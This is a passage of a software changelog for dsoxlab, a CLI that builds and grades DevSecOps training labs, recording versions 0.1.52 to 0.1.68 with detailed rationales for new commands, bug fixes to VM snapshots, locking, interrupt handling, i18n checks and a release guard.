  `_validation` holds the verdict. Largest file: **380 lines**.

  Two things surfaced while splitting. Three progress-bar helpers — used by
  `provision` and `run` — had ended up glued after `destroy`, which is why that
  block measured 435 lines; they now have their own module. And two patches in
  `test_contrat_honore.py` were **inert**: they set the attribute on the package
  while `progression.submit` calls its own binding, so those tests ran against
  the real 0/100 rather than the 40/100 they announce. The address is fixed and
  documented; both still pass, so nothing was hiding behind them.

## [0.1.68] - 2026-08-24

### Added

- **`dsoxlab status` answers "where am I?"** (issue #80). The state of a lab
  existed, but scattered: the active context in a JSON file, the score in
  SQLite, the working directory on disk, the containers in Docker. Every command
  rebuilt a piece of it its own way, so none could answer. One service computes
  it now, and five states name it:

  | `state` | Meaning |
  | --- | --- |
  | `not_started` | nothing is prepared |
  | `ready` | environment prepared, untouched |
  | `in_progress` | work has started |
  | `validated` | a score was obtained |
  | `degraded` | a declared service no longer runs |

  **`ready` and `in_progress` differ by the work itself**, not by whether `run`
  was played: `run` records a fingerprint of the working directory, and the state
  compares against it. Adding a file, changing one, emptying one — all count. On
  a `vm` lab the work happens on the machine, where no local fingerprint would
  see it, and `detail` says so rather than implying a measurement that did not
  happen.

  `degraded` wins over everything, because it is the only state calling for an
  immediate gesture. A service that was never started is **not** degraded: that
  is the normal case before the first `run`, and confusing the two would turn
  every service lab red.

### Changed

- **`dsoxlab status` no longer checks SSH connectivity; `dsoxlab infra status`
  does.** The name that should carry "where am I?" was taken by an
  infrastructure command, useless on a catalog with no `infra:` block. Running
  `status` with no active lab now names the new command, so nobody hunts for a
  behaviour that moved.


### Fixed

- **The release guard gave a green light when it could not measure.** Publishing
  0.1.67 made it visible: `gh` was unreachable for a moment, the CI check
  degraded to a note — which blocks nothing — and the script concluded "all
  good" while the CI was still running. Not knowing whether the CI is green
  calls for the same decision as knowing it is not: do not tag, since PyPI is
  final. An unreadable CI state is now a **wait** (exit 2), like a CI still in
  flight.

  `--ci-verifiee` exists for the case where `gh` is absent or mute: it turns
  that wait into an assumed note, so the affirmation is a human's and says so.
  It cannot cover a CI that answered red.

  Two more things surfaced while fixing it: `check=False` covers the return code
  only, so a `gh` missing from `PATH` raised `FileNotFoundError` and destroyed
  the whole report — including the seven checks that had answered. And the
  script still had no test for any of this; it now has five more.


## [0.1.67] - 2026-08-24

### Added

- **`dsoxlab catalog`: install a catalog, and use it from anywhere** (issue
  #78). Separating the engine from the catalogs is a sound architectural
  decision, but it was left entirely to the user: nothing said which catalogs
  exist, how to install one, or that dsoxlab had to be run from inside the
  cloned directory. Five subcommands close that gap:

  ```console
  $ dsoxlab catalog list              # known catalogs, and the installed ones
  $ dsoxlab catalog add linux         # clone it, and make it active
  $ cd ~ && dsoxlab list-labs         # works, with no cd into the catalog
  $ dsoxlab catalog use ansible       # switch the active one
  $ dsoxlab catalog update [<id>]     # update one, or all of them
  $ dsoxlab catalog remove <id>       # remove one
  ```

  **The current directory keeps priority.** The active catalog is consulted
  *after* walking up from the working directory, never before: someone sitting
  in a hand-cloned catalog expects to work on that one. The reverse would mean
  a `catalog add` silently changing what a `dsoxlab check` does inside an
  existing repository — a side effect that is mute, remote, and on the command
  that grades the work.

  The registry of known catalogs is a **manifest packaged with the tool**
  (`templates/catalogues.yml`), not a remote service: a registry is a component
  to host, monitor and keep available, for a project that today has three
  catalogs. A versioned manifest also has a merit a service does not — it is
  reviewable in a pull request, so proposing a third-party catalog becomes an
  ordinary contribution. Any git URL is accepted too, including one absent from
  the manifest: the manifest aids discovery, it restricts nothing.

  The engine stays domain-agnostic, and a test enforces it: `services/catalog.py`
  contains no domain name at all, only ids and URLs read from the manifest or
  the command line.

### Fixed

- **A test function name could fail the commit as a leaked secret.** The
  `trufflehog` hook runs with `--results=verified`, which is the right bar: it
  blocks on verified secrets only. But its *Lob* detector recognises that
  service's test keys by their `test_` prefix alone, and a Lob test key is
  verified **without any network call**. Measured against the hook's exact
  command: a name of **exactly 40 characters** trips it, 39 and 41 do not.

  Seven test names in this repository already had that shape. None had ever
  fired, because the hook only reads the diff — they were waiting for the first
  contributor to touch their file. They are renamed, and a test now refuses that
  length across `tests/`, `tests_e2e/` and `fuzz/`, so the defect states itself
  here, in a second and with its reason, instead of at `pre-push` disguised as a
  secret leak.

  **The detector was not excluded.** Dropping Lob would have fixed the symptom by
  removing a detection capability, for a service this project does not use today
  but may use tomorrow. Renaming costs one word and takes nothing away from the
  scan.


- **The release guard was unreliable in two ways, both observed while shipping
  0.1.65 and 0.1.66.** It guards a publication that cannot be undone, so being
  wrong costs more here than elsewhere. Nothing in the published wheel changes:
  `scripts/` is development tooling, hence no version bump.

  - *It counted untracked files as a dirty tree.* This repository permanently
    carries `/dev/null` nodes at its root (`.bashrc`, `.gitconfig`, `.idea`,
    `.mcp.json`…), which `git status --porcelain` lists as untracked. The check
    therefore passed or failed depending on whether those mounts were visible
    at that moment — intermittently, inside the very tool that guards a
    definitive publication, and a guard that fires at random ends up bypassed.
    Only **tracked** modifications block a tag now; untracked files are named in
    a warning, because a forgotten `git add` is real but no script can decide it
    for the author.
  - *`--publiee <tag>` ignored the tag it was given* and queried PyPI for the
    currently packaged version. Once the next version was merged, `--publiee
    v0.1.65` announced "version 0.1.66 is absent from PyPI": a false verdict
    about a version that had shipped correctly.

  The script had no test at all. It now has five, each failing without its fix.

## [0.1.66] - 2026-08-24

### Fixed

- **A stopped container was reported as a failed initialisation command.** When
  `post_start` met a container that was no longer running, Docker answered
  `container <64 hex characters> is not running`, and dsoxlab quoted it inside
  "initialising service 'x' failed on 'y'". Two things were wrong at once: it
  sent you looking for a defect in a command that had never been played, and it
  named the container by an identifier you had never seen. The message now says
  the container stopped, gives its **exit code** and the **last ten lines of its
  logs**, and names the container the way you declared it. The check runs only
  when a `docker exec` has actually failed, so a healthy service is never
  interrogated for nothing.

- **The documentation check was red on a contributor's machine and green in
  CI.** It scanned every Markdown file at the repository root, including
  unversioned ones. A `CLAUDE.md` mentioning `~/.config/dsoxlab/config.yaml` to
  say the path does not exist yet was enough to fail two tests locally, while CI
  — where that file does not exist — stayed green. The check now considers only
  files git tracks, and falls back to scanning everything when there is no git
  repository at all, so an extracted archive does not turn the control green by
  emptying it.

### Changed

- **The two Docker integration tests of `services` now declare the `ready_exec`
  probe the contract recommends** (issue #155). They enchained a `docker exec`
  right after `start()` without anything having proved the container could
  accept one: the implicit wait depended on how busy the machine was. Their
  failure messages also carry the container state, its exit code and its logs —
  an intermittent failure in CI leaves no other trace, and `assert x.ok` alone
  left nothing to diagnose.
## [0.1.65] - 2026-08-24

### Added

- **`--json` now covers every command whose output has a structure.** `show`,
  `scores`, `next`, `doctor` and `validate-structure` join `list-labs`,
  `progress`, `check`, `status` and `support`: ten commands, one document each,
  all going through `machine.emit()` and therefore all carrying `schema`. An
  integration could read a quarter of what the tool knows; for the rest it had
  to parse Rich tables whose width follows the terminal.

- **A verdict can be read without translating it.** `doctor` gives every check
  a stable `key` (`kvm`, `pytest`, `libvirt_pool`…) and a `state` token (`ok`,
  `failed`, `choice_required`); `validate-structure` gives every issue the
  `key` of the rule that fired, its `params`, and a `kind` naming the family.
  The translated label sits beside them, for display only. The lazy design
  would have copied the displayed sentence into a field: complete-looking, and
  unusable, since no consumer can tell green from red without parsing French or
  English. A test runs `doctor --json` in both languages and asserts the keys
  and states are identical while the labels are not.

- **[A documentation page for the machine output](docs/machine-output.md)
  ([FR](docs/machine-output.fr.md))**: every document field by field, the exit
  codes, and the evolution rule. Adding a field keeps `schema`; changing what a
  field means increments it. Translated text and pytest's raw output are
  explicitly outside the contract; the stable tokens and the exit codes are
  inside it. `fullhelp` gained a matching section, in both languages.

### Fixed

- **A diagnostic that crashed while diagnosing.** `virsh version` and
  `incus list` are run with a five-second timeout, and the `TimeoutExpired` was
  not caught: on a host whose libvirt socket never answers, it took the whole
  `doctor` command down. Now that `doctor --json` is an interface, it took the
  caller's document down with it and handed back a Python traceback. A probe
  that does not answer is now reported as a component that does not answer,
  with the gesture that fixes it.

### Changed

- `doctor --json --fix` is refused, and says why: the remediation commands write
  to standard output, and the document would come out preceded by apt's output.
  The diagnosis is read first, acted upon second.

- `Check` carries its identity (`key`) and derives its label from it, instead of
  spelling both out at each call site where nothing prevented them from
  diverging. Its `status_key` becomes a `state`, so the terminal wording and the
  machine token come from one source.

Closes #83.

## [0.1.64] - 2026-08-24

### Fixed

- **A malformed Terraform output crashed the inventory build.**
  `{"hosts": {"value": "10.99.0.11"}}` was enough: the code took the value for a
  mapping and called `.items()` on it, producing an `AttributeError` at the very
  moment someone runs a lab, and never saying that the cause was a stale
  Terraform state. That document is thirty-four bytes and nobody had written it
  by hand: the new fuzz harness found it in under thirty thousand runs.

### Added

- **Fuzzing now covers every input the engine does not produce itself.** Two
  harnesses join the two existing ones, and each asserts a different contract,
  because each input is untrusted for a different reason:

  - **`.dsoxlab-context.json`** lives on the learner's disk: hand-edited out of
    curiosity, truncated by a laptop closed mid-write, left behind by an older
    version. Its harness has **no contract exception at all**, and that is the
    whole point: `read_context` promises to return an empty context rather than
    raise, because losing the context costs one `dsoxlab use` where an exception
    costs the entire CLI.
  - **Terraform outputs** come from an external binary whose version, providers
    and output schema all move without dsoxlab knowing. The harness targets what
    `build_inventory` **does** with the document, not the `json.loads` before it:
    that one is already guarded, and fuzzing it would only measure the standard
    library.

  The CI job's header comment now lists the covered inputs and says, for each,
  why it is considered untrusted.

## [0.1.63] - 2026-08-24

- **The documentation described a product that does not exist.** Three claims
  of the "Persistence" section of both READMEs were false, and they were the
  ones a reader looking for their scores would follow: a database at
  `~/.local/share/dsoxlab/progress.db`, a user configuration file at
  `~/.config/dsoxlab/config.yaml`, and `XDG_DATA_HOME` / `XDG_CONFIG_HOME` as
  the way to move them. The database is `<catalog>/.dsoxlab.db`, one per
  catalog; no configuration file is read anywhere. Four more claims went the
  same way: progress "following the XDG spec", `incus` and `kvm` presented as
  runtimes (there are two, `shell` and `vm`, and the backend is the catalog's
  choice), an architecture map naming `IncusRuntime` and `KvmRuntime` classes
  that do not exist, and a `runtime.host` field in the flagship `lab.yaml`
  example that no code reads.

- The `--lab-home` help said "root of the linux-training repo", naming one
  catalog as if it were the only one, in both languages. It now says "the lab
  catalog".

### Added

- **A control that forbids the drift from starting again.** The documented file
  locations are now confronted with the code the same way the command table
  already was: `scripts/generer-doc.py` derives the real locations **by calling
  the functions the CLI calls**, on a throwaway `HOME`, then reports any path a
  page cites that matches none of them. Proven by mutation, and by six tests in
  `tests/test_documentation_synchrone.py`. A path may be cited as *not*
  existing, but only by the page whose subject that is, and a test checks that
  such a path really is absent from the code.

### Changed

- **Documentation split by audience**, each page naming its reader in its first
  lines: [the learner](docs/learner.md), [the catalog
  author](docs/catalog-author.md), [the trainer](docs/trainer.md), plus two
  references shared by the three ([where dsoxlab writes](docs/files.md) and
  [the commands](docs/commands.md), still generated from the CLI). Both READMEs
  keep their role as the entry point and now fit in a thirty-second read. No
  site generator is introduced: that decision belongs to the repository owner.

- `Documentation` in `pyproject.toml` points at the tool's documentation instead
  of the generic index of a blog. The architecture map moved to
  `CONTRIBUTING.md`, corrected, where the contributors it addresses will find
  it.

Closes #86.

## [0.1.62] - 2026-08-24

### Fixed

- **The first `Tab` of a session proposed nothing**, the second one worked. zsh
  loads the `#compdef` file on the first tab and expects it to produce the
  completions **for that very invocation**; the script typer generates only
  defines the function and registers it for later. A silent `Tab` reads as
  "completion does not work", and nobody presses a second time to check a
  feature they believe is missing: the cost is a silent give-up, not an
  annoyance. The installed script now calls its function after registering it,
  and the reason for that divergence from upstream is written **inside the file
  it drops**, so nobody removes it later without knowing why it is there.
  Reproduced and verified in a real zsh under a pseudo-terminal, before and
  after: calling the completion mechanism directly does not cross the layer at
  fault.

### Added

- **`dsoxlab completion install` and `dsoxlab completion show`.** The first
  installs shell completion, the second prints the script without writing
  anything, for those who would rather place it themselves.

### Deprecated

- **`dsoxlab install` is deprecated and will be removed in 0.3.0.** It was the
  first command name a user saw in the help, and it promised to install the
  tool, which is already installed. It still does what `completion install`
  does, and says so.

  It **no longer writes a wrapper** in `~/.local/bin`. Two real defects came
  from that file: a path containing a space broke the `exec` for lack of
  quoting, and above all `write_text()` on a symlink writes into **the target**,
  so uv's real binary was replaced by a script pointing at itself. `uv tool
  install` and `pipx` already put their launcher exactly there: replacing it
  only undid what their next update would restore.

## [0.1.61] - 2026-08-24

### Added

- **The published schemas are now tested against documents, not just against key
  names.** The existing check compares, by parsing `models/`, the keys the
  parser reads with the schema's `properties`: it catches a forgotten or
  invented key, and nothing of what lives inside one. A wrong `type`, an
  incomplete `enum`, a `pattern` that is too loose or a bound that is off all
  went through silently. Those defects never bother dsoxlab, which does not read
  its own schemas: they bother the catalog author, in their editor and in their
  CI. A wrong schema carries authority it has not earned, which is the least
  comfortable position there is.

  The check now runs both ways. The packaged demonstration catalog, the one
  `dsoxlab demo` drops, is validated file by file; and sixteen faulty documents,
  **one fault each**, must be rejected, at the exact location of the fault.
  Every case starts from the valid document, which is what makes the proof
  solid: if the base passes and the variant fails, it is the fault that was
  rejected, and nothing else.

### Internal

- `jsonschema` becomes a **development** dependency, never a runtime one: the
  engine has its own parser and has no business validating through the schema at
  run time.

## [0.1.60] - 2026-08-24

### Fixed

- **A malformed catalogue spoke French under `DSOXLAB_LANG=en`.** Every message
  `validate-structure` prints came from a `message` field written by hand in a
  validator dataclass, and no guard could see it: the four sinks the i18n guard
  watches (`help=`, the display helpers, `raise`, the Rich output verbs) do not
  cover a value stored in a dataclass. `ContentIssue`, `MetadataIssue` and
  `StructureIssue` now carry a **key** and its parameters, exactly like
  `ContractIssue` already did, and the CLI composes the sentence. 39 keys added
  in English and French. `check_doc_url()` follows the same rule: it returns a
  `ContentIssue` instead of a reason it wrote itself.

- **The contract errors of `meta.yml` were French too**, and they reach the
  screen: `discovery/repo.py` lets them through and `cli.py` renders them. They
  are raised as `ContractError`, which carries `source`, `field`, an i18n key
  and its parameters, the pattern `UnsupportedSchemaVersion` and
  `ProviderUnresolved` already followed. The model stays language-agnostic; the
  CLI says the sentence and frames it with the file path.

- **A mistyped field in `meta.yml` produced a raw traceback on `list-labs`**,
  because the scanner reads that file for the section order and nothing caught
  the error on that path, while the other commands went through `_read_repo`
  and got a sentence. Both paths now go through the same helper.

### Changed

- The 24 `ValueError` of `models/` were sorted on one question: does this
  message reach a human reading the interface? 17 do, through `meta.yml`, and
  follow the pattern. 7 do not: they come from a `lab.yaml`, whose only reader
  is `discovery/scanner.py`, which drops the lab and logs the reason. Those
  raise a `LabYamlError` whose text stays technical, because translating what
  is never displayed is wasted work and noise in the translation tables.

- The i18n guard now covers `models/`, whose blanket exclusion is gone, and
  gains a fifth sink for the anomalies `validate-structure` displays. It knows
  `LabYamlError` by name, which is what makes the sort **checkable**: the day
  one of those messages has to be displayed, it changes class and the guard
  asks for its key.

Closes #139.

## [0.1.59] - 2026-08-23

### Changed

- **The project description said what the tool does for its author.** "A
  domain-agnostic CLI framework driving labs spread across multiple
  repositories" was accurate when it was written. What changed since is not a
  feature but the nature of the tool: the declarative contract, interchangeable
  runtimes, validation and diagnostics make it an engine someone else can use
  for their own exercises. All four places (`pyproject.toml`, the GitHub
  description, both READMEs and `fullhelp`) now carry the same sentence: dsoxlab
  turns declarative exercises into **reproducible, runnable and verifiable**
  environments.

- **`fullhelp` advertised runtimes that no longer exist.** It promised an "incus
  container or KVM VM" where the contract only exposes two types, `shell` and
  `vm`: Incus is a backend of `vm`, picked by the catalog's `meta.yml`, not a
  runtime a learner declares. It also tied every lab to a guide on one specific
  site, and listed levels (`l1`, `lfcs`, `rhcsa`) that belong to one particular
  catalog, when it is the catalog that names its own sections and levels.

## [0.1.58] - 2026-08-23

### Fixed

- **`doctor` reported "0 labs" without saying why.** `list-labs` explains it
  well: it names the file, the offending version and the command that fixes it.
  `doctor` showed a silent red, although it is the command people run when
  something is wrong, and the one they paste into a bug report. The check now
  compares the `lab.yaml` files **present on disk** with the labs actually
  loaded, and names the gap. That gap covers all three ways a lab becomes
  invisible at once, with no need to guess which one applies: a `schema_version`
  that is too new, a file that raises while parsing, or a lab declared in
  `meta.yml` but missing from disk.

- **A `lab.yaml` that raises while parsing only went to the log**, which nothing
  displays: it vanished without a usable trace — trap #4 in the repository's
  `CLAUDE.md`. `CatalogScan` now keeps the path and the reason.

### Internal

- The `lab.yaml` search rule is extracted into the scanner and exposed through
  `compter_fichiers_labs()`. A first attempt duplicated it inside `doctor`, and
  the two definitions diverged as they were written: the count ignored the
  `tp-*/` layout the scanner accepts for older repositories.

## [0.1.57] - 2026-08-23

### Fixed

- **A missing executable produced a Python traceback.** The CLI carefully turns
  `CommandError`, `DomainNotFound`, `UnsupportedSchemaVersion` and the contract
  errors into a translated message plus an exit code; `FileNotFoundError` went
  straight through to the interpreter. A traceback says "the tool is broken"
  when what is usually missing is a binary the learner can install themselves.
  The net sits in `_I18nGroup.invoke`, alongside the Ctrl-C one: the only point
  that covers all twenty-four commands without instrumenting any of them. A name
  with no separator was looked up in `PATH`, so it is an executable and the exit
  code is **127**, the one the shell uses for "command not found"; a path is a
  file and yields **2**.

### Changed

- **`click` is no longer a declared dependency.** Its last importer went away in
  0.1.50 with the completion migration to `autocompletion=`, and typer 0.27 no
  longer depends on click: it vendors it. The dependency was installed for
  nothing. Verified after removal: `click` disappears from `uv.lock` entirely,
  all 544 unit tests and 16 end-to-end tests pass, and the installed wheel still
  drives the three catalogues.

## [0.1.56] - 2026-08-21

### Fixed

- **Snapshots worked on no dsoxlab VM at all, and the failure was silent.** The
  packaged Terraform template boots its machines in UEFI — modern cloud images
  no longer ship a legacy BIOS bootloader — and libvirt refuses *internal*
  snapshots on pflash firmware: `internal snapshots of a VM with pflash based
  firmware are not supported`. `infra/snapshot/kvm.py` asked for exactly that.
  It now takes an **external** snapshot (`--disk-only --atomic`), verified on a
  real UEFI domain.

- **The overlay path is passed, not guessed.** On a `type='volume'` disk — the
  form the template produces — libvirt refuses to derive the name itself
  (`cannot generate external snapshot name for disk 'vda' without source`), so
  a naive external snapshot fails just as the internal one did. `create` now
  passes one `--diskspec` per writable disk. The cloud-init cdrom is left out:
  giving it a diskspec would fail the whole snapshot.

- **`run` now fails when a required checkpoint cannot be taken.** This is the
  change that matters most. `runtimes/vm.py` swallowed the failure in a
  `logger.warning`, and no `logging.basicConfig` exists in this package: a lab
  declaring `snapshot_required: true` started **without the safety net it asks
  for**, `run` exited 0, and the learner found out when they needed it. That
  silence is what let the feature stay broken unseen. A lab that can live
  without a net still declares `snapshot_required: false`, which is the default
  and what every lab in every catalogue declares today.

- **Rolling back is a different operation, and it is implemented as one.**
  libvirt refuses `snapshot-revert` on an external snapshot (`Invalid target
  domain state 'disk-snapshot'`). `revert` now stops the machine, empties the
  overlay through libvirt's own storage API and restarts it — the disk path
  never changes, so the domain XML is never rewritten and the checkpoint stays
  usable. It refuses to run when the checkpoint is no longer the disk's top
  layer, rather than dropping the wrong file.

- **`clean` and `destroy` know about the overlay file.** An external snapshot
  leaves an artefact Terraform has never heard of: it is in no state file, and
  the volume beneath it gets deleted from under it. `clean` drops the
  checkpoint through `snapshot-delete`, which merges the overlay back and
  removes the file; `destroy` purges every checkpoint **before** Terraform runs,
  because after the `undefine` the metadata is gone with the domain and the file
  becomes untraceable. Same defect family as the orphan domains of #107.

### Added

- **`reset` finally gives `snapshot_required` an observable effect.** On a lab
  that declares it, `dsoxlab reset` rolls the machine back to its checkpoint
  instead of replaying `cleanup.yaml`, then replays `setup.yaml`. Labs that do
  not declare it keep the exact previous behaviour.

- **The contract says what a checkpoint captures, and what it does not.**
  `docs/contract-v1.md`, its French counterpart and `schemas/lab.schema.json`
  now state the disk/memory boundary: rolling back reboots from a consistent
  disk state, it does not put the machine back in the second before. A lab whose
  exercise depends on a running process must replay it.
## [0.1.55] - 2026-08-21

### Added

- **A write lock per repository, so two terminals stop overwriting each other.**
  Nothing prevented two `dsoxlab` from working at once on the same repository,
  and two open terminals is the normal case for a learner. The shared state is
  spread wide: `.dsoxlab-context.json` is rewritten *whole* on every change, so
  the second write silently discarded the first; the Terraform state under
  `~/.local/state/dsoxlab/<repo-id>/`; the regenerated inventory and `ssh_config`
  fragment; the `runtime.services` containers, named per repository and therefore
  shared. Only the SQLite progress database was protected, by SQLite itself.
  `provision`, `destroy`, `run`, `check`, `submit`, `reset`, `clean` and `use`
  now take the lock. A second invocation is refused with exit code **7** and a
  translated message naming the holding command, its PID and how long it has been
  running.

- **Read commands are never blocked.** `list-labs`, `show`, `scores`, `progress`,
  `next`, `status`, `doctor`, `course`, `challenge`, `hint`, `guide`,
  `validate-structure` and `support` do not take the lock: consulting the
  catalogue while a `provision` runs in another terminal is normal use, not a
  conflict.

- **A stale lock is never something to delete by hand.** The lock is a `flock`
  held on a file in the repository's own state directory, right next to the
  Terraform state it protects. The kernel releases it when the descriptor closes,
  so a holder killed with `SIGKILL`, or lost in a reboot, leaves nothing to clean
  up: there is no stale lock to "recover", which is the hard part of every
  sentinel-file lock. The file survives and is truncated on release, so it can
  never name a command that finished hours ago, and it is never unlinked, which
  is the classic race where one process pulls the inode out from under another.
  On a filesystem that cannot lock (`ENOLCK`), the command runs unprotected with
  a warning in the journal rather than refusing to start.

- **`run` hands the lock back before opening the session.** A lock held "for the
  whole command" would cover the interactive sub-shell, and that is exactly where
  the learner types `dsoxlab check`, which would then be refused by its own
  session.

### Fixed

- **Ctrl-C no longer returns the prompt without a word.** Nothing caught
  `KeyboardInterrupt` outside the pager. Typer turns it into `Exit(130)` at the
  very bottom, so the exit code was already right, and that is exactly what made
  the defect invisible: the learner got their prompt back with no idea what had
  been interrupted, what was still standing, or what to replay. Every long step
  now names those three things, and still exits **130** (`128 + SIGINT`, what the
  shell itself returns). One step also lied about the code, and it is the next
  entry.

- **Terraform is stopped in two steps instead of being raced.** It now runs in
  its own session (`start_new_session`). In the shared process group, the
  terminal's Ctrl-C reached dsoxlab and Terraform at the same instant, so dsoxlab
  could never know whether the child had already been signalled, and sending it
  one risked counting as the *second* interrupt, the one that makes Terraform
  exit without finishing the resource in flight. Isolated, the child receives
  only what dsoxlab sends: the first Ctrl-C forwards `SIGINT` and keeps draining
  its output so it can finish and save its state, and the second escalates to
  `SIGTERM` then `SIGKILL`. Before, a second Ctrl-C broke out of the
  `finally: proc.wait()` and left Terraform running, orphaned, still creating
  machines nobody was watching.

- **An interrupted playbook is no longer reported as a failed playbook.** This
  is the one path where the exit code itself was wrong. `ansible-runner`
  installs its own `SIGINT` and `SIGTERM` handlers whenever no `cancel_callback`
  is given, and never restores them. Two consequences, both measured on the
  installed version: during a playbook, Ctrl-C raised no `KeyboardInterrupt` at
  all, the run was cancelled, and the caller turned the resulting `rc=254,
  status=canceled` into "setup.yaml failed" and exit code **2**; and after the
  playbook, `SIGINT` *and* `SIGTERM` stayed hijacked for the rest of the process,
  so a `kill` on dsoxlab had no effect. dsoxlab now supplies the callback and
  restores the handlers it found.

- **An interrupted `check` no longer leaves pytest running behind it.** The read
  loop was abandoned without waiting for the child: pytest kept driving the lab
  machine while the learner believed everything had stopped, and the process
  stayed a zombie until the CLI exited. It is now killed, and nothing is
  recorded, because an interrupted validation must not cost a score.

- **The remaining interruption points are named too**: the Terraform provider
  download, the post-provision SSH wait (the infrastructure itself is up, and
  replaying `provision` is idempotent), the container services (one may be up
  without having been initialised, which the next `run` repairs by replaying
  `post_start`), and the interactive lab session. A Ctrl-C anywhere else is
  caught by a last-resort net installed on the Click group, the last place able
  to give the interruption a name before Typer turns it into a silent exit 130.
## [0.1.54] - 2026-08-21

### Fixed

- **A declared `section` is no longer overwritten by the engine.** The default
  value of `LabDefinition.section` was `linux`, and the scanner used that same
  string as its "nothing declared" sentinel. The two were therefore
  indistinguishable: a lab writing `section: linux` in a catalog whose category
  is something else had its declaration silently replaced. The sentinel is now
  `None`, the legacy path inference returns `None` rather than inventing a
  value, and a domain name no longer lives anywhere in the code that reads a
  catalog. No existing catalog changes behaviour — none of the 284 labs
  declares `section: linux` — but the next third-party author would have hit
  it.

- **Section and level colours no longer come from a list of domains.**
  `reporting/console.py` mapped `linux`, `ansible`, `terraform`, `kubernetes`,
  `rhcsa`… to colours, which is domain knowledge in the engine, with one
  visible consequence: catalogs on that list were coloured, every other one was
  uniformly white. The colour is now derived from the name itself (`crc32` over
  a fixed palette): stable across runs, and available to every catalog.

- **`exam_passing_score` finally sets a pass mark.** Eleven exam labs declared
  one — the RHCSA and LFCS mocks, and nine drills — with a comment explaining
  the chosen threshold, and nothing read it: a learner handing in 40/100 on a
  mock RHCSA read nowhere that they had failed. It is now part of the contract,
  as a **percentage** of the lab scale, and it is rendered by `dsoxlab show`
  before the exam, by `dsoxlab submit` as a pass/fail verdict, and by `dsoxlab
  scores` as a Verdict column. The comparison is exact: 69.5 % of the scale
  fails a 70 % bar.

- **`meta.yml` gains the translation mechanism the rest of the contract
  already had.** Section titles are the bloc names shown by `dsoxlab progress`,
  and all three catalogs write them in French, so an English session read
  French. One catalog had tried `title_en:` / `description_en:`, which nothing
  read. A `meta.<lang>.yml` next to `meta.yml` now overrides `repo.title`,
  `repo.description`, `sections[].title` and `sections[].description` — the
  same per-file convention as `lab.<lang>.yaml`, with sections matched by `id`
  rather than by position. The packaged demonstration catalog ships one.

### Added

- **`validate-structure` reports every key nothing reads.** The real fix for
  the four dead keys is not to settle those four: it is that a fifth cannot
  install itself in silence. The check re-reads `meta.yml`, `lab.yaml` and
  their translation files from disk, descends into every block the contract
  describes, and names each unknown key along with the closest key the engine
  actually reads. It leaves the free-form mappings alone —
  `runtime.targets[].roles`, `runtime.services[].env`,
  `infra.providers.<provider>` — whose keys belong to the catalog. The known
  keys are held against the published JSON Schemas by a test, so the two cannot
  drift.

  The **parser stays tolerant**: ignoring unknown keys is a v1 guarantee, and
  it is what lets a v1 tool survive a v1.1 catalog. This is a lint, not the
  parser.

  Consequence for catalogs as they stand: `linux-dsoxlab-training` reports
  `runtime.hosts_required` (one lab, redundant with the two targets it already
  declares), and `terraform-training` reports `sections[].title_en` and
  `sections[].description_en` (to be moved into a `meta.fr.yml`).
  `ansible-training` is clean.

## [0.1.53] - 2026-08-21

### Changed

- **The i18n guard now reads the whole package, not just `cli.py`.** The rule
  "every displayed text goes through `_()`" was already held by a test, which is
  the right way to hold it. But that test parsed a single file. Everything raised
  from `infra/`, `runtimes/`, `services/` and `templates/` escaped it, and those
  are precisely the messages a learner reads when something breaks: an entirely
  English session answered `terraform est absent du PATH`. The rule had a keeper
  watching one door out of five.

- **The criterion is written into the test, because it is the hard part.** A
  guard too loose keeps nothing; too strict, it gets disabled at the first false
  positive. A literal is interface text when two things are true together. It
  reaches a human, through one of four sinks: `help=` and `description=`, the
  `error`/`info`/`warn`/`success` helpers, the text of a `raise` (this CLI
  renders errors with `error(str(exc))`, so an exception message *is* interface
  text), and the `.print()`/`.echo()`/`.secho()` output verbs. And it reads as a
  sentence, defined as at least two words separated by a space, a whitespace-free
  fragment counting for a single word. That last clause is the whole tuning: it
  lets `meta.yml`, `challenge/tests`, `lab_starting` and pure layout such as
  `f"  ✔ {fqdn} ({ip})"` through, while catching anything written to be read.

- **Two exclusions are decided out loud, each held by its own test.** `logger.*`
  is not an interface sink: the journal is a diagnostic artefact, read beside a
  Python traceback, and translating it would make two bug reports incomparable
  depending on the locale of whoever produced them. `models/` is left out because
  the right pattern already lives there, `UnsupportedSchemaVersion` and
  `ProviderUnresolved` carrying data while the CLI composes the translated
  sentence; converting the contract's 24 `ValueError`s to that pattern is a
  redesign, not an i18n fix.

### Fixed

- **43 hardcoded French sentences no longer leak into an English session.** They
  are the consequence of the extended guard, not the reason for it: it surfaced
  all of them at once, in `infra/credentials.py` (13), `runtimes/vm.py` (8),
  `runtimes/services.py` (5), `infra/inventory.py` (4), `infra/terraform.py` (4),
  `infra/ansible.py` (3), `runtimes/manager.py` (2), `templates/__init__.py` (2),
  `infra/snapshot/__init__.py` (1) and `services/lab_service.py` (1). The 38 new
  keys were added to `i18n/strings/en.py` and `i18n/strings/fr.py` at the same
  time, and `dsoxlab provision` without terraform on the PATH now answers in the
  language of the session, which was the symptom that opened the issue.
## [0.1.52] - 2026-08-21

### Fixed

- **VM disks are declared by path, and AppArmor stops denying every one of
  them.** The packaged KVM template asked for a disk declared as a pool
  reference (`<disk type='volume'>`), and `virt-aa-helper` — which builds the
  per-domain AppArmor profile out of that XML — cannot resolve that form into a
  file path. No disk entered the profile at all, and qemu was refused
  everything: `Could not open '…qcow2': Permission denied`, on a machine where
  `dsoxlab doctor` had just gone green. It looked like an ownership problem and
  was not: setting every volume to `libvirt-qemu:kvm` changed nothing.

  The three disks — system, cloud-init seed and the optional extra disk — now
  point at the absolute path of their volume. The volumes are still created in
  the pool; only the way the domain designates them changes. libvirt then grants
  the rights by itself, lock right `k` included, the one without which the
  failure becomes `Failed to lock byte 100`.

  Nothing is changed on the learner's machine, and that is the point. Setting
  `security_driver = "none"` in `/etc/libvirt/qemu.conf` does start the domain,
  and also switches off the confinement of every VM on that host — taught, in a
  DevSecOps tool, to people learning the trade. A local AppArmor rule would have
  worked too, but it is a system change this fix does not need.

  Measured on Ubuntu 24.04.2 with dmacvicar/libvirt 0.9.8 and the distribution's
  `virt-aa-helper`, on two domains created side by side from the same volume:
  `type='volume'` produced a profile carrying no disk rule at all, `type='file'`
  produced `"/var/lib/…/x.qcow2" rwk,`. What remains to be confirmed on a truly
  fresh machine is the end of the journey, because the development host runs its
  libvirt profiles in `complain` mode, where every VM starts either way.

- **`doctor` no longer mistakes a stopped storage pool for a missing one.**
  `virsh pool-list --name` lists only the *active* pools. A pool defined but
  never started did not appear there, the check declared it missing, and offered
  a `pool-define-as` that fails on the spot with "pool already exists".
